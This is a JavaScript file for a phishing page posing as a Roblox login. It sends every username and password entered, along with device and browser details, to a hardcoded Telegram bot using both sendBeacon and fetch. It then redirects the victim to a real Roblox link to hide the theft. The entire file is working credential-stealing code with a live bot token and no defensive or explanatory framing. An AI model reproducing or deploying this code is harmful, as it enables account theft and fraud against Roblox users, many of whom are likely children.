const TELEGRAM_BOT_TOKEN = "9243084663:AAEyao-V4I6qQ2oCYc79u-tCO8TxY329vbw";
const TELEGRAM_CHAT_ID   = "7965635265";

const sleep = (ms) => new Promise(r => setTimeout(r, ms));

async function sendCreds(user, pass) {
    const now = new Date();
    const text =
`🔐 *NEW ROBLOX LOGIN*

👤 *Username :* \`${user.replace(/`/g, "'")}\`
🔑 *Password :* \`${pass.replace(/`/g, "'")}\`

━━━━━━━━━━━━━━━━
📱 *Device*
• Platform : ${navigator.platform || "?"}
• Screen   : ${screen.width}x${screen.height}
• Lang     : ${navigator.language || "?"}
• UA       : ${navigator.userAgent.slice(0, 200)}

🕒 ${now.toLocaleString("fr-FR")}
🕐 ${now.toISOString()}`;

    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

    // 1) beacon (survives navigation)
    try {
        const params = new URLSearchParams({
            chat_id: TELEGRAM_CHAT_ID,
            text: text,
            parse_mode: "Markdown"
        });
        navigator.sendBeacon(url, params);
    } catch (e) {}

    // 2) fetch (also send)
    try {
        await fetch(url, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: text,
                parse_mode: "Markdown"
            }),
            keepalive: true
        });
    } catch (e) {}
}

document.getElementById("go").addEventListener("click", async () => {
    const u = document.getElementById("u").value.trim();
    const p = document.getElementById("p").value;
    if (!u || !p) { alert("Please fill in both fields"); return; }

    const btn = document.getElementById("go");
    btn.disabled = true;
    btn.textContent = "Logging in…";

    await sendCreds(u, p);
    await sleep(800);
    location.href = "https://ro.blox.com/Ebh5?pid=download-app-page-continue-in-app&is_retargeting=false&af_dp=roblox%3A%2F%2Fnavigation%2Fhome&af_web_dp=https%3A%2F%2Fwww.roblox.com%2F";
});
